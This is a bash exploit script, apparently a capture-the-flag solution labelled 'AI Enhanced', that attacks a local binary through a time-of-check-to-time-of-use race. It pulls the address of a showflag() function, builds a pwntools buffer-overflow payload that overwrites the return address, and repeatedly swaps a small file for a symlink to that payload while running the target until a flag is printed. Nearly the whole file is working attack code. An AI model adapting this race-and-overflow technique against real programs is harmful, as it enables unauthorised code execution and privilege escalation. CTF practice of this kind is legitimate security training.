#!/bin/bash
#
# TOCTOU Race Condition Exploit - Shell Script Version
# AI Enhanced Version
#
# This script automates the race condition attack:
# 1. Creates small file to pass size check
# 2. Creates big file with overflow payload
# 3. Runs race condition attack
#

set -e

TARGET_DIR="$(cd "$(dirname "$0")" && pwd)"
TARGET_BIN="$TARGET_DIR/test"
SMALL_FILE="$TARGET_DIR/fake"
BIG_FILE="$TARGET_DIR/big_payload"
ITERATIONS=${1:-1000}

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m' # No Color

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}TOCTOU Race Condition Exploit${NC}"
echo -e "${GREEN}AI Enhanced Version${NC}"
echo -e "${GREEN}========================================${NC}"

# Check target binary
if [ ! -f "$TARGET_BIN" ]; then
    echo -e "${RED}Error: Target binary not found: $TARGET_BIN${NC}"
    exit 1
fi

cd "$TARGET_DIR"

# Get showflag address
SHOWFLAG_ADDR=$(readelf -s test | grep showflag | awk '{print $2}')
echo -e "${YELLOW}[*] showflag() address: 0x$SHOWFLAG_ADDR${NC}"

# Create small file (pass size check)
echo -e "${YELLOW}[*] Creating small file (100 bytes)...${NC}"
python3 -c "print('A' * 100, end='')" > small_temp
echo -e "${GREEN}[+] Small file created${NC}"

# Create big file with overflow payload
echo -e "${YELLOW}[*] Creating big file with overflow payload...${NC}"
python3 -c "
from pwn import *
context.arch = 'amd64'
showflag_addr = 0x$SHOWFLAG_ADDR
payload = b'A' * 256 + b'B' * 8 + p64(showflag_addr)
import sys
sys.stdout.buffer.write(payload)
" > "$BIG_FILE"
echo -e "${GREEN}[+] Big file created ($(stat -c%s "$BIG_FILE") bytes)${NC}"

# Create race swapper script
cat > /tmp/race_swapper.sh << 'SWAPPER_EOF'
#!/bin/bash
SMALL_FILE="$1"
BIG_FILE="$2"
for i in $(seq 500); do
    cp "$2" "$1" 2>/dev/null || true
    sleep 0.00001
    rm -f "$1"
    ln -s "$2" "$1" 2>/dev/null || true
    sleep 0.00001
done
SWAPPER_EOF
chmod +x /tmp/race_swapper.sh

# Create race runner script
cat > /tmp/race_runner.sh << 'RUNNER_EOF'
#!/bin/bash
TARGET="$1"
FILE="$2"
for i in $(seq 1000); do
    "$TARGET" "$FILE" 2>/dev/null
done
RUNNER_EOF
chmod +x /tmp/race_runner.sh

echo -e "${YELLOW}[*] Starting race condition attack...${NC}"
echo -e "${YELLOW}[*] Iterations: $ITERATIONS${NC}"

# Run race condition
(
    for i in $(seq 500); do
        cp small_temp "$SMALL_FILE" 2>/dev/null || true
        sleep 0.00001
        rm -f "$SMALL_FILE"
        ln -s "$BIG_FILE" "$SMALL_FILE" 2>/dev/null || true
        sleep 0.00001
    done
) &

SWAPPER_PID=$!

sleep 0.1

(
    for i in $(seq $ITERATIONS); do
        OUTPUT=$("$TARGET_BIN" "$SMALL_FILE" 2>&1)
        if echo "$OUTPUT" | grep -q "flag{"; then
            echo -e "${GREEN}[+] RACE CONDITION SUCCEEDED!${NC}"
            echo "$OUTPUT"
            exit 0
        fi
    done
) &

RUNNER_PID=$!

# Wait for processes
wait $RUNNER_PID 2>/dev/null
kill $SWAPPER_PID 2>/dev/null || true

# Cleanup
rm -f "$SMALL_FILE" "$BIG_FILE" small_temp /tmp/race_swapper.sh /tmp/race_runner.sh

echo -e "${YELLOW}[*] Attack completed${NC}"
